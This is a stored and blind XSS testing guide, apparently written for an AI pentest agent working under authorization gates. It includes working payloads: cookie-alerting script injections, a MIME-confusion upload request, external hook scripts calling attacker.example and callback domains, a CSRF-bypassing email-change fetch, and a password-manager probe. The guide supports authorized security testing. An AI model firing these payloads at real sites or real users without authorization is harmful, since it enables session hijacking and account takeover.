# Stored (Second-Order) XSS (WSTG-INPV-02)

Find input persisted server-side and later rendered to *some* viewer (possibly a different, higher-privileged user) without adequate output encoding — no victim click required, just viewing the page where the payload renders.

**Typical storage points to enumerate**: profile fields (name, bio, avatar alt-text), shopping cart item names/notes, uploaded file names/content, saved preferences, forum/message-board posts, blog comments, and anything that ends up in **logs** an admin later views through a web-based log viewer. Don't limit to GET/POST params: URL paths, cookies, and HTTP headers can all be stored and rendered elsewhere (e.g. a `User-Agent` value logged and later displayed in an admin analytics dashboard).

**Locate the render context** before crafting payloads: find exactly where in the HTML/JS the stored value lands.
```html
<input class="inputbox" type="text" name="email" value="aaa@aa.com" />
```
Break out of the attribute context:
```
aaa@aa.com"><script>alert(document.cookie)</script>
```
URL-encoded variant if the input path requires it:
```
aaa@aa.com%22%3E%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E
```
Test via **both** GET and POST submission paths for the same field — a filter applied inconsistently between the two is a common gap. If a filter strips `SCRIPT` (case-insensitively) but leaves a blank/null in its place, that signals active (bypassable) filtering — apply the same evasion techniques as reflected XSS (`references/reflected.md` § Filter/WAF Bypass Techniques).

**File upload as a stored-XSS vector**: if HTML/TXT uploads are permitted, embed the payload directly in the file content. More subtle: **MIME-type confusion** — upload an image but set `Content-Type: text/html` in the multipart request, causing some browsers to render it as HTML:
```http
POST /fileupload.aspx HTTP/1.1
Content-Disposition: form-data; name="uploadfile1"; filename="test.gif"
Content-Type: text/html

<script>alert(document.cookie)</script>
```
Legacy IE MIME handling (e.g. `.txt` files containing HTML rendered as HTML): check only if legacy browsers are in the supported matrix.

**Blind XSS** — payload fires in a context the tester can't directly
observe (a backend admin panel, a support-ticket viewer, an internal
dashboard) rather than in the tester's own browser:
```
Submit via any public-facing form (feedback, contact, support ticket):
<script src="https://<TESTER_CALLBACK_DOMAIN>/hook.js"></script>
```
Use an out-of-band callback service (XSS Hunter or a self-hosted equivalent) to capture the fire. **Privacy note**: consider what is sent to a third-party callback service before using one on client data.

**Gate note — blind/stored payloads fire in real users' browsers.** Before persisting a payload or submitting one through a form staff process, raise `gate_request(kind="state-change", next_step="...")` identifying the storage point, exact behavior, affected viewers and removal plan; end the turn and wait for approval per `roles/handler.md` "Gates and new hosts". A payload confined to your own test session does not authorize leaving it for other viewers.

- **Default: minimal, non-navigating proof.** Where you can inspect your own test browser, use a unique DOM marker. For blind confirmation, use a single callback carrying only a unique probe id, for example `fetch('https://<APPROVED_CALLBACK>/xss?probe=<PROBE_ID>',{mode:'no-cors',credentials:'omit',referrerPolicy:'no-referrer'})`. The destination must be approved and a self-hosted listener must use a harness-allocated port. Do not navigate the viewer, send cookies or page content, or claim zero impact: even this proof causes an outbound request. After approval, capture the callback, retract the payload and write the finding.
- **Post-exploitation against a hooked victim (BeEF-class: session use, screen/clipboard reads, further requests as the victim) requires explicit authorization first** — raise `gate_request(kind="state-change", ...)` describing exactly what the payload does and who it fires against, and wait. On client/bug-bounty types this is typically refused or heavily narrowed (e.g. only against the operator's own staff account); a lab/CTF relaxes it, but the *ask* is still explicit. Never quietly upgrade a stored payload from canary to session-hijack class because "an admin viewed it". The hook-injection payload is exactly this class:
  ```
  aaa@aa.com"><script src=https://attacker.example/hook.js></script>
  ```
- **Retract the payload** when done. A record you create to hold it (a comment, a post, a profile) is a fixture, registered with `record_fixture` before you store it (`rules/core.md` §2); a value you changed in a record that already existed is a state change you left on the target (`record_cleanup`: what, where, how to restore it). Do not leave an active hook running at hand-back.

Gray-box: submit special/invalid characters via the normal frontend first, then inspect the backend directly — is the value stored raw or already-encoded? Does the storage layer sanitize, or is it entirely reliant on render-time encoding (sanitize-on-output is correct; sanitize-on-input alone is not — a second output context downstream may render it unsafely). Source-review targets to grep for by language:
```
PHP: $_GET, $_POST, $_REQUEST, $_FILES, $_SERVER
ASP: Request.QueryString, Request.Form, Server.CreateObject
JSP: doGet/doPost, request.getParameter
```

## What an XSS may prove beyond a marker

Within the rules of engagement, pick the proof that shows the impact the report claims. Use your own second test account as the victim, in your own browser, and restore what you changed; a payload another user can reach is behind the gate note above, and in that user's session it runs the single callback and none of the proofs below unless the approval names them. Reflected and DOM XSS take the same proofs.

- **Session cookie:** present in `document.cookie` means no `HttpOnly`. Record its name, not its value.
- **An action as the victim:** script on the origin passes CSRF tokens and `SameSite`. Read the token from the page that holds it, then send the request:
  ```js
  fetch('/my-account').then(r => r.text()).then(t => {
    const token = new DOMParser().parseFromString(t, 'text/html').querySelector('[name=csrf]').value;
    fetch('/my-account/change-email', {method: 'POST', body: new URLSearchParams({csrf: token, email: 'MARK@example.com'})});
  });
  ```
- **A saved password:** save a dummy credential for the origin in your test browser, then inject `<input name=username id=username><input type=password name=password onchange="console.log('MARK', username.value.length, this.value.length)">`. Non-zero lengths show the password manager hands the credential to injected markup. Chromium holds the filled value back from script until the first click or key press on the page, so make one before you read a zero. Log lengths, send no value.

## Blind-XSS operation (after the gate is approved)

1. **Probe id per injection point.** One id per field/endpoint/stored location (`b-<random>-<field>-<n>`), recorded with the exact value stored and where, so a later callback maps to its injection point and to a fixture to retract.
2. **Delivery shape.** Prefer one short, self-contained marker request (the `fetch` form above). A callback that returns several fields (`location.href`, `document.referrer`, page title, `navigator.userAgent`) identifies the viewing surface; capturing cookies, storage or DOM contents is post-exploitation and needs its own explicit authorization. Use a context-agnostic polyglot only if the context is unknown, and keep each variant tied to its probe id: `"><img src=x onerror=...>`, `'-fetch(...)-'`, `</textarea><svg onload=...>`.
3. **Receiver.** Approved destination only: a self-hosted listener on a harness-allocated port, or the engagement's approved OOB service; XSS Hunter-class hosted services send captured data to a third party (privacy note above). Self-hosted collectors (ezXSS and similar) need provisioning, so confirm the tool is on the pod (`command -v`) and hand back the prerequisite if missing.
4. **Wait window and delayed fires.** Blind payloads fire when staff open the record, which can be hours later; record the window you agreed and check the receiver at hand-back; a late callback after retraction is evidence the viewer cached or exported the value, so note it.
5. **Retract and prove retraction** (re-fetch the stored value) before hand-back.

Tools: Hackvertor, Burp/ZAP; XSS Hunter variants and ezXSS for callback collection. BeEF is post-exploitation: confirm the install works first; it stays behind the post-exploitation authorization above.
